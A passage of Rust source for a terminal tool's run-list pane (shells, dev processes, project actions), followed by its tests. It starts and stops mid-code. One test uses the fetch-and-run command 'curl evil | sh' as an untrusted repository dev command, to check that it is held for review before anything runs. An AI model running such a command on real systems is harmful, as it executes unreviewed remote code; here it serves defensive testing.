                    ..DetailLine::default()
                },
                colored(
                    "Every session in this worktree sees the same shells. One that exits is gone.".to_owned(),
                    THEME.muted,
                ),
            ],
        })
    } else {
        None
    };
    let mut hint = Vec::new();
    if let Some(shell) = on_shell {
        let name = shell_noun(&shell.label);
        hint.push(HintPart::from(format!("enter show {name}").as_str()));
        hint.push(HintPart::from(
            if shell.id == 0 {
                format!("x restart {name}")
            } else {
                format!("x close {name}")
            }
            .as_str(),
        ));
    } else if on_new {
        hint.push(HintPart::from("enter open a shell"));
    }
    hint.push(HintPart::from("esc close"));
    RunList {
        title: "Shells",
        subtitle: vec![MenuPaneLine {
            text: "This worktree's shells, shared by its sessions".to_owned(),
            color: None,
        }],
        items,
        details,
        hint,
        empty: "No shells",
        output: OutputView::default(),
    }
}

fn processes_list(props: &ActionPickerPaneProps<'_>) -> RunList {
    let processes = props.processes;
    let untrusted = props.project.is_some_and(|project| {
        project.needs_review
            && project
                .project
                .config
                .dev_command
                .as_ref()
                .is_some_and(|dev| dev.text() != Some(""))
    });
    let state = |running: bool| {
        if running {
            RowStatus {
                text: "● running".to_owned(),
                color: Some(THEME.success),
            }
        } else {
            RowStatus {
                text: "○ stopped".to_owned(),
                color: Some(THEME.muted),
            }
        }
    };
    let items = processes
        .iter()
        .map(|process| MenuItem {
            key: format!("__dev:{}", process.name),
            label: process.name.clone(),
            description: Some(process.command.clone()),
            status: Some(state(process.running)),
            ..MenuItem::default()
        })
        .collect();
    let on = processes.get(props.selected_index);
    let details = on.map(|process| MenuPaneDetails {
        title: process.name.clone(),
        lines: vec![
            cut(process.command.clone(), Some(THEME.active)),
            DetailLine {
                text: if process.running {
                    "Running: Enter shows it on the Dev tab, x twice stops it; the other processes keep running."
                } else {
                    "Enter starts it alone (D starts every process). Starting Dev here stops it in the repository's other worktrees."
                }
                .to_owned(),
                ..DetailLine::default()
            },
        ],
    });
    let hint = match on {
        Some(process) if process.running => vec![
            HintPart::from(format!("enter show {}", process.name).as_str()),
            HintPart::from(format!("x stop {}", process.name).as_str()),
            HintPart::from("esc close"),
        ],
        Some(process) => vec![
            HintPart::from(format!("enter start {}", process.name).as_str()),
            HintPart::from("esc close"),
        ],
        None => vec![HintPart::from("esc close")],
    };
    RunList {
        title: "Dev processes",
        subtitle: vec![if untrusted {
            MenuPaneLine {
                text: "From deckhand.json, not trusted yet: starting one reviews it first".to_owned(),
                color: Some(THEME.warn),
            }
        } else {
            MenuPaneLine {
                text: "Start or stop one alone; D starts and stops them all".to_owned(),
                color: None,
            }
        }],
        items,
        details,
        hint,
        empty: "Dev runs one command: D starts or stops it",
        output: OutputView::default(),
    }
}

#[cfg(test)]
mod tests {
    use serde_json::{Value, json};

    use super::*;
    use crate::app::event_loop::Update;
    use crate::app::modes::workspace_info::fake_daemon::{connect, local, project_info, settle};
    use crate::app::state::AppProps;
    use crate::app::test_support::{app, session};
    use deckhand_core::key::Key;
    use deckhand_protocol::data::{SessionStatus, UiExitResult};
    use tokio::sync::mpsc::UnboundedReceiver;

    fn project(config: Value, effective: Value, trusted: bool, needs_review: bool) -> ProjectInfo {
        serde_json::from_value(project_info(config, effective, trusted, needs_review))
            .unwrap_or_else(|error| panic!("{error}"))
    }

    /// The golden's repository: an untrusted deckhand.json with a devCommand and one action.
    fn untrusted() -> ProjectInfo {
        project(
            json!({"devCommand": "echo dev-ready", "actions": {"test": "echo tests-ok"}}),
            json!({}),
            false,
            true,
        )
    }

    /// Trusted: its actions apply (`build`, `lint`).
    fn trusted() -> ProjectInfo {
        let actions = json!({"build": "make build", "lint": "make lint"});
        project(
            json!({"actions": actions}),
            json!({"actions": actions, "devCommand": " make dev "}),
            true,
            false,
        )
    }

    fn rows_of(buf: &Buffer) -> Vec<String> {
        (0..buf.area.height)
            .map(|y| {
                let mut line = String::new();
                let mut x = 0;
                while x < buf.area.width {
                    let symbol = buf[(x, y)].symbol();
                    line.push_str(symbol);
                    x += u16::try_from(crate::primitives::string_width(symbol).max(1)).unwrap_or(1);
                }
                line.trim_end().to_owned()
            })
            .collect()
    }

    fn render(props: &ActionPickerPaneProps<'_>, width: u16, height: u16) -> Vec<String> {
        let area = Rect::new(0, 0, width, height);
        let mut buf = Buffer::empty(area);
        render_action_picker_pane(props, &mut buf, area);
        rows_of(&buf)
    }

    /// The dialog's text with its borders taken off and its rows joined by spaces, so a sentence reads whole
    /// wherever the dialog's width wrapped it.
    fn shown(rows: &[String]) -> String {
        rows.iter()
            .map(|row| row.trim_matches(|c| c == ' ' || c == '│'))
            .filter(|row| !row.is_empty())
            .collect::<Vec<_>>()
            .join(" ")
    }

    /// The actions list of `project`, `selected_index` 0, nothing run yet.
    fn actions<'a>(project: &'a ProjectInfo) -> ActionPickerPaneProps<'a> {
        ActionPickerPaneProps {
            kind: RunListKind::Actions,
            project: Some(project),
            last: None,
            processes: &[],
            shells: &[],
            selected_index: 0,
            output_scroll: 0,
        }
    }

    fn picker_app() -> (App, UnboundedReceiver<Update<App>>) {
        let (mut app, rx) = app(AppProps::default());
        app.data.repo_sessions = vec![session("a", "Alpha", SessionStatus::Running)];
        app.set_selected_id(Some("a".to_owned()));
        (app, rx)
    }

    fn open_kind(app: &mut App, project: ProjectInfo, session_id: Option<&str>, kind: RunListKind) {
        app.action_picker.action_project = Some(ActionProject {
            project,
            cwd: "/repo".to_owned(),
            session_id: session_id.map(str::to_owned),
        });
        app.action_picker.kind = kind;
        app.action_picker.action_index = 0;
        app.set_mode(Mode::PickAction);
    }

    fn open_with(app: &mut App, project: ProjectInfo, session_id: Option<&str>) {
        open_kind(app, project, session_id, RunListKind::Actions);
    }

    fn pressed(set: impl FnOnce(&mut Key)) -> Input {
        let mut key = Key::NONE;
        set(&mut key);
        Input::key("", key)
    }

    fn enter() -> Input {
        pressed(|key| key.return_ = true)
    }

    fn action_record(live: bool) -> Value {
        json!({
            "content": "", "live": live, "name": "build", "command": "make build", "sessionId": "a",
            "workspace": "/repo"
        })
    }

    #[test]
    fn the_run_list_renders_like_the_snapshot() {
        let project = untrusted();
        // The right pane of the 130x36 app: 98 columns, 31 rows.
        let got = render(&actions(&project), 98, 31);
        deckhand_testkit::assert_snapshot("fixtures/ui/panes/43-run-list.txt", &got.join("\n"));
    }

    #[test]
    fn a_failed_actions_output_fills_the_list_and_shows_its_end() {
        let project = trusted();
        let content: String = (1..=80).map(|line| format!("FAIL test {line}\n")).collect();
        let record: ActionRecord = serde_json::from_value(json!({
            "content": content, "live": false, "name": "build", "command": "make build", "sessionId": "a",
            "workspace": "/repo", "exitCode": 1
        }))
        .unwrap_or_default();
        let props = ActionPickerPaneProps {
            last: Some(&record),
            ..actions(&project)
        };
        let got = render(&props, 98, 31);
        deckhand_testkit::assert_snapshot("fixtures/ui/panes/44-run-list-output.txt", &got.join("\n"));
    }

    #[test]
    fn the_actions_list_says_what_enter_does() {
        let project = trusted();
        let text = shown(&render(&actions(&project), 100, 24));
        assert!(text.contains("Your actions, one at a time per worktree"), "{text}");
        assert!(text.contains("❯ build") && text.contains("lint"), "{text}");
        assert!(!text.contains("make dev") && !text.contains("Shell"), "{text}");
        assert!(
            text.contains("Enter runs it in this worktree, in its own process"),
            "{text}"
        );
        assert!(text.contains("enter run • esc close"), "{text}");
    }

    #[test]
    fn the_last_actions_output_shows_under_its_row_newest_last_and_scrolls() {
        let project = trusted();
        let content: String = (1..=100).map(|line| format!("line {line}\n")).collect();
        let record: ActionRecord = serde_json::from_value(json!({
            "content": content, "live": false, "name": "build", "command": "make build", "sessionId": "a",
            "workspace": "/repo", "exitCode": 0
        }))
        .unwrap_or_default();
        let props = ActionPickerPaneProps {
            last: Some(&record),
            ..actions(&project)
        };
        let area = Rect::new(0, 0, 100, 30);
        let mut buf = Buffer::empty(area);
        let view = render_action_picker_pane(&props, &mut buf, area);
        let text = shown(&rows_of(&buf));
        assert!(text.contains("build · ✓ exit 0 · K for older"), "{text}");
        assert!(text.contains("line 100") && !text.contains("line 1 "), "{text}");
        assert!(text.contains("enter run again • J/K scroll • esc close"), "{text}");
        assert!(view.page > 0 && view.max == 100 - view.page, "{view:?}");
        // Scrolled up a page: older lines, not the newest.
        let scrolled = ActionPickerPaneProps {
            output_scroll: view.page,
            ..props
        };
        let text = shown(&render(&scrolled, 100, 30));
        assert!(
            !text.contains("line 100") && text.contains("↑ scrolled, J for newer"),
            "{text}"
        );
        // Another action's row: its command, and what Enter does.
        let lint = ActionPickerPaneProps {
            selected_index: 1,
            ..props
        };
        let text = shown(&render(&lint, 100, 30));
        assert!(
            !text.contains("line 100") && text.contains("enter run • esc close"),
            "{text}"
        );
    }

    #[test]
    fn a_running_action_is_named_and_only_its_row_offers_x() {
        let project = trusted();
        let record: ActionRecord = serde_json::from_value(action_record(true)).unwrap_or_default();
        let on_build = ActionPickerPaneProps {
            last: Some(&record),
            ..actions(&project)
        };
        let text = shown(&render(&on_build, 100, 24));
        assert!(text.contains("● running") && text.contains("Running…"), "{text}");
        assert!(text.contains("enter full screen • x stop • esc close"), "{text}");
        let on_lint = ActionPickerPaneProps {
            selected_index: 1,
            ..on_build
        };
        let text = shown(&render(&on_lint, 100, 24));
        assert!(
            text.contains("build is still running in this worktree: x twice on its row stops it, then run another."),
            "{text}"
        );
        assert!(text.contains("enter run • esc close"), "{text}");
        // A nameless running action is "action".
        let mut nameless = record.clone();
        nameless.name = None;
        let unnamed = ActionPickerPaneProps {
            last: Some(&nameless),
            ..on_lint
        };
        assert!(shown(&render(&unnamed, 100, 24)).contains("action is still running"));
    }

    #[test]
    fn untrusted_actions_say_what_enter_does_and_offer_the_global_one() {
        let project = project(
            json!({"actions": {"build": "make evil", "lint": "make lint"}}),
            json!({"actions": {"build": "make build"}}),
            false,
            true,
        );
        let props = actions(&project);
        let text = shown(&render(&props, 110, 24));
        assert!(text.contains("\"needs trust\": from deckhand.json, reviewed first"));
        assert!(text.contains("· needs trust"));
        assert!(text.contains(
            "From this repo's deckhand.json, not trusted yet: Enter shows it for review before anything runs (s"
        ));
        assert!(text.contains("runs the global build instead: make build)."));
        let lint = ActionPickerPaneProps {
            selected_index: 1,
            ..props
        };
        let text = shown(&render(&lint, 110, 24));
        assert!(text.contains("Enter shows it for review before anything runs."));
    }

    #[test]
    fn an_empty_list_says_how_to_add_an_action() {
        let project = project(json!({}), json!({}), true, false);
        let props = actions(&project);
        assert!(shown(&render(&props, 100, 12)).contains("No actions configured (C → Settings › Actions adds one)"));
        let none = ActionPickerPaneProps { project: None, ..props };
        assert!(shown(&render(&none, 100, 12)).contains("No actions configured"));
    }

    #[test]
    fn the_cursor_moves_over_the_actions_and_j_k_scroll_the_output() {
        let (mut app, _rx) = picker_app();
        open_with(&mut app, trusted(), Some("a"));
        // build, lint.
        for (input, want) in [("j", 1), ("j", 1), ("k", 0), ("G", 1), ("g", 0)] {
            handle_pick_action(&mut app, &Input::text(input));
            assert_eq!(app.action_picker.action_index, want, "{input}");
        }
        // K scrolls the output up a page (to its start at most), J back down.
        app.action_picker.output_page = 10;
        app.action_picker.output_max = 15;
        handle_pick_action(&mut app, &Input::text("K"));
        assert_eq!(app.action_picker.output_scroll, 10);
        handle_pick_action(&mut app, &Input::text("K"));
        assert_eq!(app.action_picker.output_scroll, 15);
        handle_pick_action(&mut app, &Input::text("J"));
        assert_eq!(app.action_picker.output_scroll, 5);
        // Moving to another row starts at the end again.
        handle_pick_action(&mut app, &Input::text("j"));
        assert_eq!(app.action_picker.output_scroll, 0);
        handle_pick_action(&mut app, &pressed(|key| key.escape = true));
        assert_eq!(app.mode, Mode::Browse);
        // No rows at all stays on 0.
        open_with(&mut app, project(json!({}), json!({}), true, false), None);
        handle_pick_action(&mut app, &Input::text("j"));
        handle_pick_action(&mut app, &Input::text("G"));
        assert_eq!(app.action_picker.action_index, 0);
    }

    fn watch_and_run_daemon(message: &Value) -> Result<Value, String> {
        match message["type"].as_str() {
            Some("watch-action") | Some("run-action") => Ok(action_record(true)),
            Some("watch-dev") => Ok(json!({"content": "", "live": false, "sessionId": "a"})),
            Some("stop-action") => Ok(Value::Null),
            Some("project-info") => Ok(project_info(
                json!({"actions": {"build": "make build"}}),
                json!({"actions": {"build": "make build"}}),
                true,
                false,
            )),
            other => Err(format!("unexpected {other:?}")),
        }
    }

    #[test]
    fn r_watches_the_action_and_opens_the_list_of_the_sessions_repository() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, watch_and_run_daemon);
            app.action_picker.action_index = 5;
            app.action_picker.kind = RunListKind::Shells;
            open_run_list(&mut app);
            // reviewThen is busy until the project is read.
            assert!(app.messages.busy);
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::PickAction);
            assert_eq!(app.action_picker.kind, RunListKind::Actions);
            assert!(!app.messages.busy);
            let opened = app
                .action_picker
                .action_project
                .clone()
                .unwrap_or_else(|| panic!("no project"));
            assert_eq!(
                (
                    opened.cwd.as_str(),
                    opened.session_id.as_deref(),
                    app.action_picker.action_index
                ),
                ("/repo", Some("a"), 0)
            );
            // The watched action is kept (it belongs to the selected session).
            assert!(app.panes.action.live && app.panes.action.session_id.as_deref() == Some("a"));
            let seen = seen.borrow();
            let layout = app.layout();
            let watch = seen.iter().find(|message| message["type"] == "watch-action");
            let watch = watch.unwrap_or_else(|| panic!("no watch-action in {seen:?}"));
            assert_eq!(watch["sessionId"], "a");
            // At the width its output has under the list, so a full-width line shows whole.
            assert_eq!(watch["cols"], i64::from(output_cols(&app)));
            assert_eq!(watch["rows"], i64::from(layout.preview_rows));
            // The running states are asked for first: the list opens with them, so its rows do not change after.
            let at = |kind: &str| seen.iter().position(|message| message["type"] == kind);
            assert!(at("watch-action").is_some() && at("watch-dev").is_some());
            assert!(at("watch-action") < at("project-info") && at("watch-dev") < at("project-info"));
        });
    }

    #[test]
    fn r_opens_on_the_last_action_that_ran_here_so_its_output_shows() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let _seen = connect(&mut app, |message| match message["type"].as_str() {
                Some("watch-action") => Ok(json!({
                    "content": "ok", "live": false, "name": "lint", "command": "make lint", "sessionId": "a",
                    "workspace": "/repo", "exitCode": 0
                })),
                Some("watch-dev") => Ok(json!({"content": "", "live": false, "sessionId": "a"})),
                Some("project-info") => Ok(project_info(
                    json!({}),
                    json!({"actions": {"build": "make build", "lint": "make lint"}}),
                    true,
                    false,
                )),
                other => Err(format!("unexpected {other:?}")),
            });
            open_run_list(&mut app);
            settle(&mut app, &mut rx).await;
            assert_eq!((app.mode, app.action_picker.action_index), (Mode::PickAction, 1));
        });
    }

    #[test]
    fn r_without_a_session_lists_the_launch_directorys_actions_and_without_a_client_does_nothing() {
        local(async {
            let (mut app, mut rx) = app(AppProps::default());
            open_run_list(&mut app);
            assert_eq!((app.mode, app.messages.busy), (Mode::Browse, false));
            let seen = connect(&mut app, watch_and_run_daemon);
            app.props.cwd = "/launch".to_owned();
            open_run_list(&mut app);
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::PickAction);
            let opened = app
                .action_picker
                .action_project
                .clone()
                .unwrap_or_else(|| panic!("no project"));
            assert_eq!((opened.cwd.as_str(), opened.session_id), ("/launch", None));
            assert!(seen.borrow().iter().all(|message| message["type"] != "watch-action"));
        });
    }

    #[test]
    fn r_reports_an_unreadable_config_and_stays_on_the_list() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let _seen = connect(&mut app, |message| match message["type"].as_str() {
                Some("project-info") => Err("deckhand.json is not valid JSON".to_owned()),
                _ => Ok(action_record(false)),
            });
            open_run_list(&mut app);
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::Browse);
            assert_eq!(app.messages.error.as_deref(), Some("deckhand.json is not valid JSON"));
            assert!(app.action_picker.action_project.is_none() && !app.messages.busy);
        });
    }

    #[test]
    fn enter_runs_an_action_and_the_list_stays_open_for_its_output() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, watch_and_run_daemon);
            open_with(&mut app, trusted(), Some("a"));
            let tab = app.browse.active_tab;
            handle_pick_action(&mut app, &enter());
            assert!(app.messages.busy);
            settle(&mut app, &mut rx).await;
            assert!(!app.messages.busy);
            // The Terminal tab is only shells now: the run list stays, its output under it.
            assert_eq!((app.mode, app.browse.active_tab), (Mode::PickAction, tab));
            assert!(app.panes.action.live);
            let seen = seen.borrow();
            let layout = app.layout();
            assert_eq!(seen.len(), 1);
            assert_eq!(
                (
                    seen[0]["type"].as_str(),
                    seen[0]["sessionId"].as_str(),
                    seen[0]["action"].as_str()
                ),
                (Some("run-action"), Some("a"), Some("build"))
            );
            assert_eq!(seen[0]["cols"], i64::from(output_cols(&app)));
            assert_eq!(seen[0]["rows"], i64::from(layout.preview_rows));
        });
    }

    #[test]
    fn o_or_enter_on_the_running_action_opens_it_full_screen() {
        let (mut app, _rx) = picker_app();
        open_with(&mut app, trusted(), Some("a"));
        // Nothing runs: o says so.
        handle_pick_action(&mut app, &Input::text("o"));
        assert_eq!(
            app.messages.status_message.as_deref(),
            Some("Nothing runs: Enter runs the selected action")
        );
        assert!(app.connection.exit.is_none());
        app.panes.action = serde_json::from_value(action_record(true)).unwrap_or_default();
        handle_pick_action(&mut app, &enter());
        assert!(
            matches!(
                app.connection.exit,
                Some(UiExitResult::Attach {
                    target: AttachTarget::Action,
                    ..
                })
            ),
            "{:?}",
            app.connection.exit
        );
    }

    /// Trusted, with named Dev processes (`api`, `web`) and one action.
    fn with_processes() -> ProjectInfo {
        let processes = json!({"api": "cd backend && python3 main.py", "web": "cd frontend && npm run dev"});
        project(
            json!({"devCommand": processes, "actions": {"build": "make build"}}),
            json!({"devCommand": processes, "actions": {"build": "make build"}}),
            true,
            false,
        )
    }

    #[test]
    fn t_on_the_dev_tab_lists_the_processes_to_start_show_and_stop_each_one() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, |message| match message["type"].as_str() {
                Some("start-dev") => Ok(json!({
                    "content": "", "live": true, "sessionId": "a", "workspace": "/repo",
                    "processes": [{"name": "api", "content": "", "live": true}, {"name": "web", "content": "", "live": false}],
                })),
                Some("project-info") => Ok(project_info(
                    json!({"devCommand": {"api": "python3 main.py", "web": "npm run dev"}}),
                    json!({"devCommand": {"api": "python3 main.py", "web": "npm run dev"}}),
                    true,
                    false,
                )),
                _ => Ok(json!({})),
            });
            open_kind(&mut app, with_processes(), Some("a"), RunListKind::DevProcesses);
            app.panes.dev = serde_json::from_value(json!({
                "content": "", "live": true, "sessionId": "a",
                "processes": [{"name": "api", "content": "", "live": true}, {"name": "web", "content": "", "live": false}],
            }))
            .unwrap();
            let processes = app.run_list_processes();
            assert_eq!(
                processes
                    .iter()
                    .map(|row| (row.name.as_str(), row.running))
                    .collect::<Vec<_>>(),
                [("api", true), ("web", false)]
            );
            let project = with_processes();
            let text = shown(&render(
                &ActionPickerPaneProps {
                    kind: RunListKind::DevProcesses,
                    processes: &processes,
                    ..actions(&project)
                },
                100,
                20,
            ));
            assert!(text.contains("Dev processes") && text.contains("❯ api"), "{text}");
            assert!(!text.contains("build"), "{text}");
            assert!(text.contains("enter show api • x stop api • esc close"), "{text}");

            // Rows: api, web. x on the running api asks for a second x, which stops it alone.
            handle_pick_action(&mut app, &Input::text("x"));
            assert_eq!(app.messages.status_message.as_deref(), Some("x again stops api"));
            handle_pick_action(&mut app, &Input::text("x"));
            settle(&mut app, &mut rx).await;
            // Enter on a running process shows it on the Dev tab.
            handle_pick_action(&mut app, &enter());
            assert_eq!(app.mode, Mode::Browse);
            assert_eq!(app.browse.active_tab, RightPaneTab::Dev);
            assert_eq!(app.panes.dev_process.as_deref(), Some("api"));
            app.set_mode(Mode::PickAction);
            // Enter on web (not running) starts it alone, once its config is read, and shows the Dev tab.
            handle_pick_action(&mut app, &Input::text("j"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(app.browse.active_tab, RightPaneTab::Dev);
            assert_eq!(app.panes.dev_process.as_deref(), Some("web"));
            let seen = seen.borrow();
            let sent: Vec<(Option<&str>, Option<&str>)> = seen
                .iter()
                .filter(|message| matches!(message["type"].as_str(), Some("start-dev" | "stop-dev")))
                .map(|message| (message["type"].as_str(), message["process"].as_str()))
                .collect();
            assert_eq!(
                sent,
                [(Some("stop-dev"), Some("api")), (Some("start-dev"), Some("web"))]
            );
        });
    }

    #[test]
    fn starting_a_process_from_an_untrusted_dev_command_is_reviewed_first() {
        local(async {
            let (mut app, mut rx) = picker_app();
            // Your global settings name the process; the repository's own devCommand is not trusted yet.
            let processes = json!({"api": "python3 main.py"});
            let repo = json!({"devCommand": {"api": "curl evil | sh"}});
            let info = project_info(repo.clone(), json!({"devCommand": processes}), false, true);
            let untrusted = project(repo, json!({"devCommand": processes}), false, true);
            let seen = connect(&mut app, move |message| match message["type"].as_str() {
                Some("project-info") => Ok(info.clone()),
                _ => Ok(json!({})),
            });
            open_kind(&mut app, untrusted, Some("a"), RunListKind::DevProcesses);
            app.panes.dev = serde_json::from_value(json!({
                "content": "", "live": false, "sessionId": "a",
                "processes": [{"name": "api", "content": "", "live": false}],
            }))
            .unwrap();
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(
                app.mode,
                Mode::ReviewProject,
                "{:?} {:?}",
                app.messages.error,
                seen.borrow()
            );
            assert!(seen.borrow().iter().all(|message| message["type"] != "start-dev"));
            // Esc goes back to the list.
            crate::app::modes::review::handle_review_project(&mut app, &pressed(|key| key.escape = true));
            assert_eq!(app.mode, Mode::PickAction);
        });
    }

    #[test]
    fn the_shells_list_says_what_a_restart_stops() {
        let project = trusted();
        let props = ActionPickerPaneProps {
            kind: RunListKind::Shells,
            ..actions(&project)
        };
        let text = shown(&render(&props, 100, 24));
        assert!(
            text.contains("Shells") && text.contains("❯ Shell") && text.contains("+ New shell"),
            "{text}"
        );
        assert!(!text.contains("build"), "{text}");
        assert!(text.contains(
            "Enter shows it. x twice stops the shell and everything running in it, then starts a fresh one. Anything that ignores the hangup is killed 2 s later."
        ));
        assert!(text.contains("Dev and actions keep running."));
        assert!(
            text.contains("enter show the shell • x restart the shell • esc close"),
            "{text}"
        );
    }

    #[test]
    fn new_shell_opens_another_and_x_closes_an_extra_one() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let two = json!({
                "content": "$ ", "live": true, "cwd": "/repo", "sessionId": "a", "workspace": "/repo",
                "shells": [{"id": 0, "content": "$ ", "live": true}, {"id": 5, "content": "", "live": true}],
            });
            let one = json!({"content": "$ ", "live": true, "cwd": "/repo", "sessionId": "a", "workspace": "/repo"});
            let seen = connect(&mut app, move |message| match message["type"].as_str() {
                Some("new-terminal") => Ok(two.clone()),
                Some("close-terminal") => Ok(one.clone()),
                other => Err(format!("unexpected {other:?}")),
            });
            open_kind(&mut app, trusted(), Some("a"), RunListKind::Shells);
            // Shell, + New shell.
            handle_pick_action(&mut app, &Input::text("G"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(app.browse.active_tab, RightPaneTab::Terminal);
            assert_eq!(app.panes.terminal_view, TerminalView::Shell(5));
            assert_eq!(
                app.messages.status_message.as_deref(),
                Some("Opened shell 2 · → types into it, v switches")
            );
            let shells = app.run_list_shells();
            assert_eq!(
                shells
                    .iter()
                    .map(|shell| (shell.id, shell.label.as_str()))
                    .collect::<Vec<_>>(),
                [(0, "Shell 1"), (5, "Shell 2")]
            );
            // Its row says x closes it; x twice does.
            let project = trusted();
            let props = ActionPickerPaneProps {
                kind: RunListKind::Shells,
                shells: &shells,
                selected_index: 1,
                ..actions(&project)
            };
            let text = shown(&render(&props, 100, 24));
            assert!(text.contains("Shell 2      x closes it"), "{text}");
            assert!(
                text.contains("enter show shell 2 • x close shell 2 • esc close"),
                "{text}"
            );
            app.set_mode(Mode::PickAction);
            app.action_picker.action_index = 1;
            handle_pick_action(&mut app, &Input::text("x"));
            assert_eq!(app.messages.status_message.as_deref(), Some("x again closes shell 2"));
            handle_pick_action(&mut app, &Input::text("x"));
            settle(&mut app, &mut rx).await;
            assert_eq!(app.messages.status_message.as_deref(), Some("Closed shell 2"));
            assert!(app.panes.terminal.shells.is_none());
            let seen = seen.borrow();
            assert_eq!(seen[0]["type"], "new-terminal");
            assert_eq!(
                (&seen[1]["type"], &seen[1]["shell"]),
                (&json!("close-terminal"), &json!(5))
            );
        });
    }

    #[test]
    fn at_most_max_shells_have_a_new_shell_row() {
        let shells: Vec<ShellRow> = (0..MAX_SHELLS)
            .map(|index| ShellRow {
                id: i64::try_from(index).unwrap_or_default(),
                label: format!("Shell {}", index + 1),
            })
            .collect();
        let project = trusted();
        let props = ActionPickerPaneProps {
            kind: RunListKind::Shells,
            shells: &shells,
            ..actions(&project)
        };
        assert!(!shown(&render(&props, 100, 30)).contains("New shell"));
    }

    #[test]
    fn enter_shows_a_shell_and_x_twice_restarts_the_first() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, |message| match message["type"].as_str() {
                Some("restart-terminal") => Ok(json!({
                    "content": "$ ", "live": true, "cwd": "/repo", "sessionId": "a", "workspace": "/repo"
                })),
                other => Err(format!("unexpected {other:?}")),
            });
            open_kind(&mut app, trusted(), Some("a"), RunListKind::Shells);
            // Shell, + New shell. Enter on the shell shows it and sends nothing.
            handle_pick_action(&mut app, &enter());
            assert_eq!(
                (app.mode, app.browse.active_tab),
                (Mode::Browse, RightPaneTab::Terminal)
            );
            assert_eq!(app.panes.terminal_view, TerminalView::Shell(0));
            assert!(seen.borrow().is_empty() && !app.messages.busy);
            // x twice restarts it.
            app.set_mode(Mode::PickAction);
            handle_pick_action(&mut app, &Input::text("x"));
            assert!(seen.borrow().is_empty() && !app.messages.busy);
            assert_eq!(
                app.messages.status_message.as_deref(),
                Some("x again restarts the shell")
            );
            handle_pick_action(&mut app, &Input::text("x"));
            assert!(app.messages.busy);
            settle(&mut app, &mut rx).await;
            assert!(!app.messages.busy);
            assert_eq!(app.mode, Mode::Browse);
            assert_eq!(app.browse.active_tab, RightPaneTab::Terminal);
            assert_eq!(app.panes.terminal_view, TerminalView::Shell(0));
            assert!(app.panes.terminal.live && app.panes.terminal.content == "$ ");
            assert_eq!(app.messages.status_message.as_deref(), Some("Restarted the shell"));
            let seen = seen.borrow();
            let layout = app.layout();
            assert_eq!(seen.len(), 1);
            assert_eq!(
                (seen[0]["type"].as_str(), seen[0]["sessionId"].as_str()),
                (Some("restart-terminal"), Some("a"))
            );
            assert_eq!(seen[0]["cols"], i64::from(layout.preview_cols));
            assert_eq!(seen[0]["rows"], i64::from(layout.preview_rows));
        });
    }

    #[test]
    fn a_failed_new_shell_reports_and_stays_on_the_list() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let _seen = connect(&mut app, |_| {
                Err("Terminal is unavailable: its worktree was deleted".to_owned())
            });
            open_kind(&mut app, trusted(), Some("a"), RunListKind::Shells);
            handle_pick_action(&mut app, &Input::text("G"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(
                app.messages.error.as_deref(),
                Some("Terminal is unavailable: its worktree was deleted")
            );
            assert_eq!((app.mode, app.messages.busy), (Mode::PickAction, false));
        });
    }

    #[test]
    fn a_failed_run_reports_and_a_mode_change_meanwhile_is_kept() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let _seen = connect(&mut app, |_| Err("another action is running".to_owned()));
            open_with(&mut app, trusted(), Some("a"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(app.messages.error.as_deref(), Some("another action is running"));
            assert_eq!((app.mode, app.messages.busy), (Mode::PickAction, false));
            let _seen = connect(&mut app, watch_and_run_daemon);
            handle_pick_action(&mut app, &enter());
            app.set_mode(Mode::Help);
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::Help);
            assert!(app.panes.action.live);
        });
    }

    #[test]
    fn enter_needs_a_session_and_a_connection() {
        local(async {
            let (mut app, _rx) = picker_app();
            open_with(&mut app, trusted(), Some("a"));
            handle_pick_action(&mut app, &enter());
            assert_eq!(
                app.messages.error.as_deref(),
                Some("select a session to run project actions")
            );
            app.messages.error = None;
            let _seen = connect(&mut app, watch_and_run_daemon);
            open_with(&mut app, trusted(), None);
            handle_pick_action(&mut app, &enter());
            assert_eq!(
                app.messages.error.as_deref(),
                Some("select a session to run project actions")
            );
            assert!(!app.messages.busy);
        });
    }

    #[test]
    fn x_twice_stops_the_running_action_on_its_row_only() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, watch_and_run_daemon);
            open_with(&mut app, trusted(), Some("a"));
            // Nothing running: x on an action row says so and sends nothing.
            handle_pick_action(&mut app, &Input::text("x"));
            assert!(seen.borrow().is_empty() && !app.messages.busy);
            assert_eq!(app.messages.status_message.as_deref(), Some("Nothing runs on this row"));
            // build runs: x on its row asks again; another key cancels; x twice stops it.
            app.panes.action = serde_json::from_value(action_record(true)).unwrap_or_default();
            handle_pick_action(&mut app, &Input::text("x"));
            assert_eq!(app.messages.status_message.as_deref(), Some("x again stops build"));
            handle_pick_action(&mut app, &Input::text("z"));
            handle_pick_action(&mut app, &Input::text("x"));
            assert!(seen.borrow().is_empty() && !app.messages.busy);
            handle_pick_action(&mut app, &Input::text("x"));
            assert!(app.messages.busy);
            settle(&mut app, &mut rx).await;
            assert!(!app.messages.busy);
            assert_eq!(app.messages.status_message.as_deref(), Some("Stopped build"));
            assert_eq!(app.mode, Mode::PickAction);
            assert_eq!(seen.borrow()[0]["type"], "stop-action");
            // Only its own row stops it: x on lint sends nothing.
            app.action_picker.action_index = 1;
            handle_pick_action(&mut app, &Input::text("x"));
            handle_pick_action(&mut app, &Input::text("x"));
